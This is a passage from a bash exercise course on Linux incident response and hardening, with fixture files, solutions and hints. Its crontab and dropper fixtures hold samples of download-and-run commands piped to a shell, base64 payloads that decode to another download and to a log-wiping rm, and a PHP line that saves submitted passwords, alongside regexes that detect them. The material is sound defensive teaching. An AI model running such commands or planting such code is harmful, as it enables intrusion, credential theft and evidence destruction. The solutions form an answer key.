#!/bin/bash
awk -F: '$3 == 0 && $1 != "root" {print "UID 0: " $1}' image/etc/passwd
awk -F: '$7 != "/usr/sbin/nologin" && $7 != "/sbin/nologin" && $7 != "/bin/false" {print "login: " $1, $7}' image/etc/passwd
```

## hints

- An awk rule is `condition {action}`: `$3 == 0 && $1 != "root" {print ...}`.
- Two separate awk commands make the "all UID 0 lines first" order easy.
- In awk, strings next to each other are joined: `print "UID 0: " $1`.

## debrief

UID 0 twins (`useradd -o -u 0`) and service accounts quietly given a real shell are both on every Linux persistence checklist. Working on a mounted image, rather than the live host, means a rootkit cannot lie to your tools.

## check

- case main: The suspect server
- case quiet: A clean server

@@@ level sh-60
title: Who is new here?
act: 3
concepts: comm, sort, process substitution
read: bash-pipes, linux-accounts

## brief

`monday.txt` and `friday.txt` list the accounts on a server, in no special order. Compare them. Print the new accounts first and then the missing ones, each group in alphabetical order:

```text
+ backup2
- dan
```

If nothing changed, print `no changes`.

## files

```file monday.txt
root
ana
dan
www-data
```

```file friday.txt
www-data
backup2
ana
root
```

```file monday.txt case=many
eve
bob
al
```

```file friday.txt case=many
zed
bobby
al
```

```file monday.txt case=same
root
ana
```

```file friday.txt case=same
ana
root
```

## starter

```bash starter
#!/bin/bash
sort monday.txt > old.txt
sort friday.txt > new.txt
```

## solution

```bash solution
#!/bin/bash
sort monday.txt > old.txt
sort friday.txt > new.txt

CHANGES=$(
  comm -13 old.txt new.txt | sed 's/^/+ /'
  comm -23 old.txt new.txt | sed 's/^/- /'
)
echo "${CHANGES:-no changes}"
```

## hints

- `comm` compares two **sorted** files. It has three columns: only in the first, only in the second, and in both.
- The options hide columns. `comm -13` leaves only what is new, and `comm -23` leaves only what has gone.
- `sed 's/^/+ /'` puts `+ ` at the start of each line.
- Catch it all in a variable, and use `${CHANGES:-no changes}`.

## debrief

An account that nobody remembers making is one of the clearest signs of a break-in. Keep a list from a good day, and this check takes a second.

## check

- case main: One in, one out
- case many: Names that start the same
- case same: Same names, different order

@@@ level sh-61
title: Between the hours
act: 3
concepts: awk, comparing text, variables in awk
read: bash-awk

## brief

The script gets a start and an end time. Print every line of `events.log` from the start up to and **including** the end, then how many there were:

```text
02:14:09 web01 login root
02:15:00 web01 new file /tmp/x
2 events
```

The time is the first thing on every line.

## files

```file events.log
02:13:59 web01 backup done
02:14:09 web01 login root
02:15:00 web01 new file /tmp/x
02:15:01 web01 logout root
09:00:00 db02 login ana
```

```args case=main
02:14:00
02:15:00
```

```args case=none
03:00:00
04:00:00
```

```args case=wide
02:15:01
23:59:59
```

## starter

```bash starter
#!/bin/bash
awk '{ print }' events.log
```

## solution

```bash solution
#!/bin/bash
awk -v from="$1" -v to="$2" '
  $1 >= from && $1 <= to { print; n++ }
  END { print n + 0, "events" }
' events.log
```

## hints

- `awk -v from="$1"` hands a Bash variable to awk.
- Times written like this sort properly as text, so `$1 >= from && $1 <= to` works.
- Count with `n++`, and print the count in an `END` block. `n + 0` shows 0 when nothing matched.

## debrief

"What happened between 02:14 and 02:20, on every machine?" is most of an investigation. It only works if the clocks agree, so check that first.

## check

- case main: One minute
- case none: A quiet hour
- case wide: The rest of the day

@@@ level sh-10
title: Loose permissions
act: 3
concepts: find, -perm, -type
read: bash-find, linux-permissions

## brief

Two kinds of file permission are worth hunting on a web server:

- **world-writable** files (anyone can change them): `find ... -perm -0002`
- **setuid** programs (run with their owner's privileges): `find ... -perm -4000`

Search `srv/` for regular files of each kind and print them sorted, world-writable first:

```text
world-writable: srv/app/config.php
setuid: srv/tools/backup-helper
```

## files

```file srv/app/index.php mode=644
<?php echo "home"; ?>
```

```file srv/app/config.php mode=666
<?php $db = "prod"; ?>
```

```file srv/app/cache/session.dat mode=646
cache
```

```file srv/tools/backup-helper mode=4755 owner=root
ELF fake backup helper
```

```file srv/tools/report.sh mode=755
#!/bin/sh
echo report
```

```dir srv/uploads mode=777
```

```file srv/tools/netcheck mode=4711 owner=root case=more
ELF fake
```

```file srv/app/.env mode=777 case=more
SECRET=1
```

## starter

```bash starter
#!/bin/bash
find srv -type f
```

## solution

```bash solution
#!/bin/bash
find srv -type f -perm -0002 | sort | while read -r f; do echo "world-writable: $f"; done
find srv -type f -perm -4000 | sort | while read -r f; do echo "setuid: $f"; done
```

## hints

- `-perm -0002` means "at least the world-write bit is set"; `-perm -4000` means "the setuid bit is set".
- `-type f` keeps regular files only, so the world-writable `srv/uploads` directory is not listed.
- `find` lists files in no promised order: pipe through `sort`.
- `while read -r f; do echo "prefix: $f"; done` adds a prefix to each line.

## debrief

A world-writable `config.php` lets any local user change what the site runs; a setuid helper with a bug is a straight path to root. `find / -perm -4000 2>/dev/null` is one of the first commands in every Linux privilege-escalation checklist, for attackers and defenders alike.

## check

- case main: The web server tree
- case more: Hidden files and another helper

@@@ level sh-11
title: Cron review
act: 3
concepts: while read, [[ =~ ]], grep -n
read: bash-loops, bash-tests, linux-persistence

## brief

Cron is a favourite persistence spot. Review the crontab files under `image/` (in sorted order). For each line that is not blank and not a comment, report every reason it looks malicious:

- `download piped to shell`: `curl` or `wget` with a `| sh` or `| bash` later on the line
- `runs from temp`: mentions `/tmp/`, `/var/tmp/` or `/dev/shm/`
- `base64 decode`: contains `base64 -d` or `base64 --decode`

Print `file:line: reasons` with the reasons in that order, joined by `, `, then `N suspicious entries`.

## files

```file image/etc/crontab
# m h dom mon dow user command
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/var/spool/cron/crontabs/deploy
# deploy's jobs
0 3 * * * /home/deploy/bin/rotate-logs.sh
@reboot /dev/shm/.x/kworker >/dev/null 2>&1
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
```

```file image/var/spool/cron/crontabs/www-data case=more
* * * * * wget -q -O- http://198.51.100.20/m | sh -s /tmp/.cache
30 2 * * * /usr/bin/find /tmp -mtime +7 -delete
```

## starter

```bash starter
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    # Skip blanks and comments, then test the line against each rule.
  done < "$file"
done
echo "$count suspicious entries"
```

## solution

```bash solution
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    [[ -z "${line// /}" || $line == \#* ]] && continue
    reasons=()
    [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]] && reasons+=("download piped to shell")
    [[ $line =~ /tmp/|/var/tmp/|/dev/shm/ ]] && reasons+=("runs from temp")
    [[ $line =~ base64\ (-d|--decode) ]] && reasons+=("base64 decode")
    if [ "${#reasons[@]}" -gt 0 ]; then
      joined=$(printf '%s, ' "${reasons[@]}")
      echo "$file:$n: ${joined%, }"
      count=$((count + 1))
    fi
  done < "$file"
done
echo "$count suspicious entries"
```

## hints

- Skip a line with `[[ $line == \#* ]] && continue` for comments; `[[ -z "${line// /}" ]]` is true for blank lines.
- `[[ $line =~ regex ]]` tests a regular expression. Write the regex unquoted: `(curl|wget).*\|[[:space:]]*(ba)?sh`.
- Collect reasons in an array (`reasons+=("...")`), then join them with `printf '%s, ' "${reasons[@]}"` and trim the last `, ` with `${joined%, }`.
- `/tmp -mtime` in the clean-up job has no trailing slash after `tmp`, so it should not count as "runs from temp".

## debrief

The `base64` line decodes to another `curl | sh`: attackers wrap one layer around the obvious pattern to slip past simple greps. That is why reviews look for the wrapper techniques (decode, eval, temp paths) as well as the payloads themselves.

## check

- case main: Two crontabs
- case more: Another user's jobs

@@@ level sh-12
title: Private or public?
act: 3
concepts: functions, return codes, IFS, local
read: bash-functions, networking-ranges

## brief

Write the function `is_private IP`. It **returns** status 0 (true) for a private or loopback IPv4 address and 1 otherwise, printing nothing. Private here means:

- `10.0.0.0/8`, `172.16.0.0/12` (172.16 to 172.31), `192.168.0.0/16`
- loopback `127.0.0.0/8`

The checker calls your function for a list of addresses and prints the verdicts.

## starter

```bash starter
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  # return 0 for private ranges, 1 otherwise
  return 1
}
```

## solution

```bash solution
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  if [ "$a" -eq 10 ] || [ "$a" -eq 127 ]; then return 0; fi
  if [ "$a" -eq 172 ] && [ "$b" -ge 16 ] && [ "$b" -le 31 ]; then return 0; fi
  if [ "$a" -eq 192 ] && [ "$b" -eq 168 ]; then return 0; fi
  return 1
}
```

```bash tail
for ip in 10.1.2.3 172.15.0.1 172.16.0.1 172.31.255.255 172.32.0.1 192.168.1.20 192.169.0.1 127.0.0.1 8.8.8.8 203.0.113.9; do
  if is_private "$ip"; then echo "$ip private"; else echo "$ip public"; fi
done
```

## hints

- `IFS=. read -r a b c d <<< "$1"` splits the address on dots into four variables.
- `[ "$a" -eq 10 ]` compares numbers; chain tests with `&&` and `||`.
- 172.16.0.0/12 covers second octets 16 to 31 inclusive: `[ "$b" -ge 16 ] && [ "$b" -le 31 ]`.

## debrief

Knowing which addresses are internal is the first step of triage: a burst of failures from `10.x` is probably a broken script, while the same from a public address is an attack. Python's `ipaddress` has `is_private` built in; in shell you write it yourself, and the 172.16/12 edge is the usual mistake.

## check

- case main: Classifies every address

@@@ level sh-27
title: Toolbox
act: 4
concepts: functions, local, return values
read: bash-functions

## brief

Write three small functions. Each prints its answer and changes **no** variable outside itself:

- `max N...`: the largest of its whole-number arguments
- `join_by SEP ITEM...`: the items joined with `SEP`, which can be longer than one character
- `contains WORD ITEM...`: prints nothing, and succeeds only if `WORD` is one of the items

The checker sets variables with common names first and makes sure that they survive.

## starter

```bash starter
#!/bin/bash
max() {
  max=$1
  echo "$max"
}

join_by() {
  :
}

contains() {
  :
}
```

## solution

```bash solution
#!/bin/bash
max() {
  local best=$1 n
  for n in "$@"; do
    ((n > best)) && best=$n
  done
  echo "$best"
}

join_by() {
  local sep=$1 out=$2 item
  shift 2
  for item in "$@"; do
    out+=$sep$item
  done
  echo "$out"
}

contains() {
  local want=$1 item
  shift
  for item in "$@"; do
    [[ $item == "$want" ]] && return 0
  done
  return 1
}
```

```bash tail
i=I n=N item=ITEM out=OUT best=BEST sep=SEP want=WANT max=MAX result=RESULT word=WORD
max 3 9 2
max -5 -2 -9
max 7
join_by ', ' web01 'db server' cam07
join_by - one
contains ssh http ssh dns && echo "found ssh"
contains ss http ssh dns || echo "no ss"
contains '*' a b || echo "no star"
echo "$i $n $item $out $best $sep $want $max $result $word"
```

## hints

- `local name=value` keeps a variable inside the function.
- `shift` drops the first argument, so `"$@"` is what remains.
- Start `max` with the first argument, not 0, or negative numbers go wrong.
- `return 0` means yes and `return 1` means no.
- Quote the right-hand side in `[[ $item == "$want" ]]`, or `*` matches anything.

## debrief

Without `local`, every variable in Bash is global. Two functions that both use `i` will quietly break each other. Make `local` a habit.

## check

- case main: All three, with nothing leaking out

@@@ level sh-28
title: Look it up
act: 4
concepts: declare -A, associative arrays
read: bash-arrays

## brief

`owners.txt` maps a server to its team, as `web01 platform`. `alerts.txt` has one server name per line, and names repeat.

Count alerts per **team**. Servers with no owner count under `unowned`. Print the teams with the most alerts first, and alphabetically when counts are equal:

```text
4 platform
2 data
1 unowned
```

Read each file once, and use associative arrays.

## files

```file owners.txt
web01 platform
web02 platform
db01 data
hr01 people
```

```file alerts.txt
web01
db01
web02
web01
cam07
db01
web02
```

```file alerts.txt case=ties
hr01
db01
ghost1
ghost2
hr01
```

## starter

```bash starter
#!/bin/bash
declare -A owner
while read -r server team; do
  owner[$server]=$team
done < owners.txt

echo "${owner[web01]}"
```

## solution

```bash solution
#!/bin/bash
declare -A owner count
while read -r server team; do
  owner[$server]=$team
done < owners.txt

while read -r server; do
  team=${owner[$server]:-unowned}
  count[$team]=$((${count[$team]:-0} + 1))
done < alerts.txt

for team in "${!count[@]}"; do
  echo "${count[$team]} $team"
done | sort -k1,1nr -k2
```

## hints

- `declare -A` makes an array whose keys are words. Without it, every word becomes position 0.
- `${owner[$server]:-unowned}` supplies a value when there is none.
- `"${!count[@]}"` lists the keys, in no useful order.
- `sort -k1,1nr -k2` sorts by number, largest first, then by name.

## debrief

A lookup table beats running `grep` inside a loop: each file is read once however many alerts there are. When a script needs nested data or a lot of arithmetic, that is the time to move to Python.

## check

- case main: Three teams
- case ties: Equal counts
- require /declare\s+-A|local\s+-A|typeset\s+-A/: Use an associative array (declare -A).

@@@ level sh-29
title: Proper options
act: 4
concepts: getopts, OPTARG, shift, defaults
read: bash-getopts

## brief

Give a script real options. `main.sh [-v] [-l LEVEL] [-o FILE] HOST...`

- `-l` sets the level. The default is `info`.
- `-o` sets the output file. The default is `none`.
- `-v` turns on verbose. Options can be combined, as in `-vl warn`.
- everything left is a host

Print:

```text
level=info output=none verbose=no
host web01
```

For an unknown option, a missing value or no hosts at all, print `usage: main.sh [-v] [-l LEVEL] [-o FILE] HOST...` and exit with status 2.

## files

```args case=main
-l
warn
web01
db 02
```

```args case=joined
-vl
debug
-o
out.txt
web01
```

```args case=unknown
-x
web01
```

```args case=novalue
web01
-l
```

```args case=missing
-v
-l
```

## starter

```bash starter
#!/bin/bash
level=info
while getopts "l:" option; do
  case $option in
    l) level=$OPTARG ;;
  esac
done
echo "level=$level"
```

## solution

```bash solution
#!/bin/bash
usage() {
  echo "usage: main.sh [-v] [-l LEVEL] [-o FILE] HOST..."
  exit 2
}

level=info output=none verbose=no
while getopts ":vl:o:" option; do
  case $option in
    v) verbose=yes ;;
    l) level=$OPTARG ;;
    o) output=$OPTARG ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
(($#)) || usage

echo "level=$level output=$output verbose=$verbose"
for host in "$@"; do
  echo "host $host"
done
```

## hints

- In `":vl:o:"`, a colon **after** a letter means that it takes a value.
- The colon at the very front tells `getopts` to stay quiet, so you can print your own message.
- For an unknown option or a missing value, `$option` becomes `?` or `:`. A `*)` branch catches both.
- `shift $((OPTIND - 1))` removes the options and leaves the hosts.

## debrief

`getopts` follows the usual rules: options come first, short flags can be joined, and parsing stops at the first plain word. In the fourth hidden case, `-l` comes after a host, so it counts as a host itself.

## check

- case main: A level and two hosts
- case joined: Joined flags and a file
- case unknown: An option that does not exist
- case novalue: An option after a host
- case missing: An option with no value
- exit unknown 2
- exit missing 2
- require /getopts/: Use getopts to read the options.

@@@ level sh-30
title: Down the tree
act: 4
concepts: recursion, local, depth
read: bash-recursion, linux-processes

## brief

`ps.txt` lists processes as `PID PPID NAME`, where `PPID` is the parent. Write a recursive function that prints the tree below process 1, two spaces deeper at each level:

```text
1 init
  210 sshd
    388 bash
```

Children print in the order they appear in the file. After the tree, print `depth: N`, where process 1 alone is depth 1.

## files

```file ps.txt
1 0 init
210 1 sshd
300 1 nginx
388 210 bash
301 300 nginx
412 388 vim
302 300 nginx
```

```file ps.txt case=chain
5 4 e
4 3 d
3 2 c
2 1 b
1 0 a
```

```file ps.txt case=alone
1 0 init
9 8 stray
```

## starter

```bash starter
#!/bin/bash
show() {
  pid=$1
  while read -r child parent name; do
    if [[ $parent == "$pid" ]]; then
      echo "$child $name"
    fi
  done < ps.txt
}
show 0
```

## solution

```bash solution
#!/bin/bash
deepest=0
show() {
  local wanted=$1 level=$2 child parent name
  while read -r child parent name; do
    [[ $parent == "$wanted" ]] || continue
    printf '%*s%s %s\n' $(((level - 1) * 2)) '' "$child" "$name"
    ((level > deepest)) && deepest=$level
    show "$child" $((level + 1))
  done < ps.txt
}
show 0 1
echo "depth: $deepest"
```

## hints

- After printing a child, call the same function for that child.
- Without `local`, the inner call overwrites the outer call's variables. This is the usual bug.
- Pass the level as a second argument, and add 1 on each call.
- `printf '%*s' 4 ''` prints four spaces.

## debrief

The shape is the same as in any language: handle one item, then call yourself on what is below it. Process trees matter in investigations. A web server that starts a shell is a warning sign, and only the tree shows it.

## check

- case main: Three branches
- case chain: A straight line, listed backwards
- case alone: One process and a stray

@@@ level sh-31
title: Last in, first out
act: 4
concepts: local -n, array append, unset
read: bash-arrays, bash-functions

## brief

Bash has no classes, but functions can share a structure if you pass the **name** of an array. Write a stack:

- `push NAME ITEM`: add an item to the array called `NAME`
- `pop NAME`: remove the newest item and store it in the variable `REPLY`. Return 1 if the stack is empty.
- `size NAME`: print how many items there are

Several stacks must work side by side, and items can contain spaces.

## starter

```bash starter
#!/bin/bash
push() {
  local -n stack=$1
  :
}

pop() {
  return 1
}

size() {
  echo 0
}
```

## solution

```bash solution
#!/bin/bash
push() {
  local -n stack=$1
  stack+=("$2")
}

pop() {
  local -n stack=$1
  ((${#stack[@]})) || return 1
  REPLY=${stack[-1]}
  unset 'stack[-1]'
}

size() {
  local -n stack=$1
  echo "${#stack[@]}"
}
```

```bash tail
undo=() todo=()
push undo "edit hosts"
push undo "add rule"
push todo "call ana"
size undo
size todo
pop undo && echo "popped: $REPLY"
push undo "close port"
pop undo && echo "popped: $REPLY"
pop undo && echo "popped: $REPLY"
pop undo || echo "undo is empty"
size undo
echo "left: ${todo[*]}"
```

## hints

- `local -n stack=$1` makes `stack` another name for the caller's array.
- `stack+=("$2")` adds one item. Without the brackets, it glues text to item 0.
- `${stack[-1]}` is the last item, and `unset 'stack[-1]'` removes it.
- Quote the `unset`, so Bash does not treat the brackets as a file pattern.

## debrief

Name references let a function change the caller's data without global variables. Printing the popped value instead would mean calling `$(pop undo)`, which runs in a subshell where the removal is lost.

## check

- case main: Two stacks side by side

@@@ level sh-63
title: Look before you leap
act: 4
concepts: dry runs, functions, "$@"
read: bash-functions, bash-quoting

## brief

A script that deletes things should be able to **show** you what it would do. Write one that removes every `.tmp` file in the `work` folder:

- each deletion goes through a function called `run`
- normally, `run` does what it is told
- if the script's first argument is `-n`, `run` only prints `would run:` and the command

At the end, print how many `.tmp` files there were: `2 files`. Some names contain spaces.

## files

```file work/a.tmp
x
```

```file "work/old notes.tmp"
x
```

```file work/keep.txt
x
```

```args case=main
-n
```

```args case=real
```

## starter

```bash starter
#!/bin/bash
run() {
  "$@"
}

rm work/a.tmp
```

## solution

```bash solution
#!/bin/bash
DRY=$1

run() {
  if [[ $DRY == -n ]]; then
    echo "would run: $*"
  else
    "$@"
  fi
}

COUNT=0
for FILE in work/*.tmp; do
  run rm "$FILE"
  COUNT=$((COUNT + 1))
done
echo "$COUNT files"
```

```bash tail
echo "--- left"
ls work
```

## hints

- Save the script's `$1` before the function. Inside a function, `$1` means the function's own argument.
- `"$@"` is every argument, each one kept whole. On a line by itself it runs them as a command.
- `"$*"` joins them into one piece of text, which is what you want for the message.
- Loop over `work/*.tmp` and call `run rm "$FILE"`.

## debrief

Many good tools have this: `rsync -n`, `make -n`, `git clean -n`. Use it every time you are about to do something you cannot undo.

## check

- case main: Dry run
- case real: For real

@@@ level sh-64
title: Make room
act: 4
concepts: rotation, counting down, mv
read: bash-loops, bash-tests

## brief

Logs are **rotated** so that they do not grow for ever. Write a script that rotates `app.log`, keeping at most `$1` old copies:

- `app.log.1` becomes `app.log.2`, `app.log.2` becomes `app.log.3`, and so on
- a copy that would go past the limit is deleted
- `app.log` becomes `app.log.1`, and a new, empty `app.log` is made

Some numbers may be missing. Print nothing.

## files

```file app.log
today
```

```file app.log.1
yesterday
```

```file app.log.2
two days ago
```

```args case=main
3
```

```args case=full
2
```

```args case=gap
5
```

```file app.log.4 case=gap
four days ago
```

## starter

```bash starter
#!/bin/bash
KEEP=$1
mv app.log app.log.1
```

## solution

```bash solution
#!/bin/bash
KEEP=$1

rm -f "app.log.$KEEP"
for ((N = KEEP - 1; N >= 1; N--)); do
  if [[ -e app.log.$N ]]; then
    mv "app.log.$N" "app.log.$((N + 1))"
  fi
done
mv app.log app.log.1
touch app.log
```

```bash tail
for FILE in app.log*; do
  echo "$FILE: $(cat "$FILE")"
done
```

## hints

- Start from the **oldest**. If you move 1 to 2 first, you lose the old 2.
- Delete number `KEEP` first, then count down from `KEEP - 1` to 1.
- `[[ -e app.log.$N ]]` checks that a copy exists before you move it.

## debrief

Rotation decides how far back you can look. Many break-ins are found weeks later, so a limit of a few days can mean the answer has already been deleted.

## check

- case main: Room for one more
- case full: The oldest has to go
- case gap: A missing number

@@@ level sh-32
title: Test your script
act: 4
concepts: testing, comparing output, printf
read: bash-testing, bash-functions

## brief

Write a tiny test helper, `expect NAME WANT COMMAND ARGS...`. It runs the command and compares what it prints with `WANT`:

- the same: print `pass NAME`
- different: print `FAIL NAME: wanted [WANT] got [ACTUAL]`

Keep totals in `passed` and `failed`. Then write `finish`, which prints `N passed, M failed` and returns 1 if anything failed.

A test must never stop the ones after it, even if the command fails.

## starter

```bash starter
#!/bin/bash
passed=0 failed=0

expect() {
  local name=$1 want=$2
  shift 2
  "$@"
}

finish() {
  echo "$passed passed, $failed failed"
}
```

## solution

```bash solution
#!/bin/bash
passed=0 failed=0

expect() {
  local name=$1 want=$2 got
  shift 2
  got=$("$@")
  if [[ $got == "$want" ]]; then
    passed=$((passed + 1))
    echo "pass $name"
  else
    failed=$((failed + 1))
    echo "FAIL $name: wanted [$want] got [$got]"
  fi
}

finish() {
  echo "$passed passed, $failed failed"
  ((failed == 0))
}
```

```bash tail
upper() { echo "${1^^}"; }
port_of() { echo "${1##*:}"; }
give_up() { echo "stopping"; exit 9; }

expect "upper case" "ABC" upper abc
expect "port" "443" port_of web01:443
expect "with spaces" "A B" upper "a b"
expect "is literal" "*" upper abc
expect "survives exit" "stopping" give_up
finish || echo "finish returned 1"
passed=0 failed=0
expect "alone" "X" upper x
finish && echo "all good"
```

## hints

- After `shift 2`, `"$@"` is the command with its arguments. `got=$("$@")` runs it and keeps the output.
- `$( )` runs in a subshell, so an `exit` inside it does not end your script.
- Quote `"$want"` inside `[[ ]]`, or `*` will match everything.
- Update the totals in `expect` itself, not in a subshell, or the change is lost.

## debrief

Forty lines like these are enough to test a real script. For more, look at `bats`, which adds set-up steps and reports. `shellcheck` finds many bugs before you run anything at all.

## check

- case main: Passing, failing and exiting commands

@@@ level sh-62
title: The one that got in
act: 3
concepts: awk arrays, state, order of events
read: bash-awk, linux-ssh

## brief

Thousands of failed logins are noise. A **success right after** a run of failures is not.

Each line of `logins.txt` is `time address user result`. For each address, count the failures **in a row**. When it succeeds after **3 or more**, print:

```text
203.0.113.9 got in as admin after 4 failures
```

A success sets that address's count back to 0.

## files

```file logins.txt
02:00:01 203.0.113.9 root fail
02:00:02 203.0.113.9 root fail
02:00:03 10.0.0.5 ana fail
02:00:04 203.0.113.9 admin fail
02:00:05 10.0.0.5 ana ok
02:00:06 203.0.113.9 admin fail
02:00:07 203.0.113.9 admin ok
02:00:08 203.0.113.9 admin ok
```

```file logins.txt case=resets
01:00:00 198.51.100.7 ben fail
01:00:01 198.51.100.7 ben fail
01:00:02 198.51.100.7 ben ok
01:00:03 198.51.100.7 ben fail
01:00:04 198.51.100.7 ben ok
01:00:05 192.0.2.44 cat fail
01:00:06 192.0.2.44 cat fail
01:00:07 192.0.2.44 cat fail
01:00:08 192.0.2.44 dan ok
```

## starter

```bash starter
#!/bin/bash
awk '$4 == "fail" { fails[$2]++ }' logins.txt
```

## solution

```bash solution
#!/bin/bash
awk '
  $4 == "fail" { fails[$2]++ }
  $4 == "ok" {
    if (fails[$2] >= 3) print $2, "got in as", $3, "after", fails[$2], "failures"
    fails[$2] = 0
  }
' logins.txt
```

## hints

- `fails[$2]++` keeps a count for each address. That part is done.
- Add a second block for `$4 == "ok"`.
- Inside it, print if the count is 3 or more. Then set the count to 0, whatever it was.

## debrief

This is one of the best detection rules there is. It is quiet, and when it fires, somebody has a password they should not have.

## check

- case main: One attacker, one typing mistake
- case resets: Counts that start again

@@@ level sh-13
title: Tamper check
act: 5
concepts: sha256sum, while read, file tests
read: bash-hashing

## brief

The deployment left a manifest of known-good hashes, `manifest.sha256`, in the format `sha256sum` writes (`hash  path`). Check every entry:

- if the file is missing: `MISSING path`
- if its hash differs: `MODIFIED path`

Finish with `N problem(s)`; if everything matches, print `All files intact` instead.

## files

```file manifest.sha256
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
4b1e0e5bd0a5a7cfbd7a1ba3e1c6b3c3a2b6f1d8e8a0c9e2d4f5a6b7c8d9e0f1  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/index.html
<h1>Kestrel Freight</h1>
```

```file site/login.php
<?php include "auth.php"; file_put_contents("/tmp/.c", $_POST["pass"]); ?>
```

```file manifest.sha256 case=intact
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
7ce3801ceb050388b5a5c64c37f40450befebcb598fd0520b8f78a062d8189e4  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/login.php case=intact
<?php include "auth.php"; ?>
```

```file site/robots.txt case=intact
User-agent: *
Disallow: /admin/
```

## starter

```bash starter
#!/bin/bash
problems=0
while read -r expected path; do
  # Check the file exists, then compare its hash.
  :
done < manifest.sha256
echo "$problems problem(s)"
```

## solution

```bash solution
#!/bin/bash
problems=0
while read -r expected path; do
  if [ ! -f "$path" ]; then
    echo "MISSING $path"
    problems=$((problems + 1))
    continue
  fi
  actual=$(sha256sum "$path" | awk '{print $1}')
  if [ "$actual" != "$expected" ]; then
    echo "MODIFIED $path"
    problems=$((problems + 1))
  fi
done < manifest.sha256
if [ "$problems" -eq 0 ]; then
  echo "All files intact"
else
  echo "$problems problem(s)"
fi
```

## hints

- `while read -r expected path; do ... done < manifest.sha256` reads the two columns of each line.
- `[ ! -f "$path" ]` is true when the file does not exist.
- `sha256sum "$path" | awk '{print $1}'` gives just the hash.
- `sha256sum -c manifest.sha256` does the whole check in one go; here you are rebuilding it so you can control the output.

## debrief

File integrity monitoring (AIDE, Tripwire, osquery's FIM) works exactly like this, and only as well as the manifest is protected: an attacker who can rewrite `manifest.sha256` can hide anything. Real deployments sign the manifest or keep it off the host.

## check

- case main: The deployed site
- case intact: Nothing changed

@@@ level sh-14
title: Decode the dropper
act: 5
concepts: grep -o, base64 -d, loops
read: bash-encoding

## brief

The cron review turned up lines that run `echo <base64> | base64 -d | sh`. Pull each encoded blob out of `suspicious.txt`, decode it, and print what it would have run:

```text
[1] curl -s http://203.0.113.77/k | sh
```

Number the payloads from 1 in file order. A blob is the word straight after `echo` when the line pipes it into `base64 -d` or `base64 --decode`.

## files

```file suspicious.txt
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
*/5 * * * * echo hello from cron >> /var/log/cron-test.log
@reboot echo d2dldCAtcU8tIGh0dHA6Ly8xOTguNTEuMTAwLjIwL20gfCBiYXNoCg== | base64 --decode | bash
```

```file suspicious.txt case=one
0 * * * * echo cm0gLXJmIC92YXIvbG9nLyoK | base64 -d | sh
```

## starter

```bash starter
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  # Decode $blob and print it with its number.
done
```

## solution

```bash solution
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  echo "[$n] $(echo "$blob" | base64 -d)"
done
```

## hints

- `grep -oE` prints only the matching part of each line, one match per line.
- `read -r _ blob _` keeps the second word (the blob) and throws the rest away.
- `echo "$blob" | base64 -d` decodes it; wrap that in `$( )` to print it on the same line as the number.

## debrief

Decoding inside a sandbox is fine; piping the result into `sh` to "see what it does" is not. Always decode to text and read it. The hidden payload here wipes logs: attackers often clean up after themselves.

## check

- case main: Two encoded payloads
- case one: A destructive payload

@@@ level sh-15
title: SSH audit
act: 5
concepts: config parsing, case-insensitive matching, defaults
read: bash-loops, linux-ssh

## brief

Audit `image/etc/ssh/sshd_config` against this policy, printing `PASS` or `FAIL` for each setting in this order:

| Setting | Required | Default if absent |
| --- | --- | --- |
| PermitRootLogin | `no` | `prohibit-password` |
| PasswordAuthentication | `no` | `yes` |
| PermitEmptyPasswords | `no` | `no` |
| X11Forwarding | `no` | `no` |
| MaxAuthTries | `4` or fewer | `6` |

```text
FAIL PermitRootLogin=yes
PASS PasswordAuthentication=no
```

Two sshd quirks matter: keywords are **case-insensitive**, and when a keyword appears twice, **the first value wins**. Ignore comments and blank lines.

## files

```file image/etc/ssh/sshd_config
# Kestrel hardened baseline (2023)
Port 22
PermitRootLogin yes
#PasswordAuthentication yes
passwordauthentication no
X11Forwarding yes
MaxAuthTries 3
PasswordAuthentication yes
Subsystem sftp /usr/lib/openssh/sftp-server
```

```file image/etc/ssh/sshd_config case=empty
# everything left at the defaults
Port 2222
```

## starter

```bash starter
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

# value KEYWORD DEFAULT: print the first value set for KEYWORD, or DEFAULT
value() {
  echo "$2"
}

v=$(value PermitRootLogin prohibit-password)
if [ "$v" = "no" ]; then echo "PASS PermitRootLogin=$v"; else echo "FAIL PermitRootLogin=$v"; fi
```

## solution

```bash solution
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

value() {
  local found
  found=$(grep -iE "^[[:space:]]*$1[[:space:]]+" "$CONFIG" | head -1 | awk '{print $2}')
  echo "${found:-$2}"
}

check_no() {
  local v
  v=$(value "$1" "$2")
  if [ "$v" = "no" ]; then echo "PASS $1=$v"; else echo "FAIL $1=$v"; fi
}

check_no PermitRootLogin prohibit-password
check_no PasswordAuthentication yes
check_no PermitEmptyPasswords no
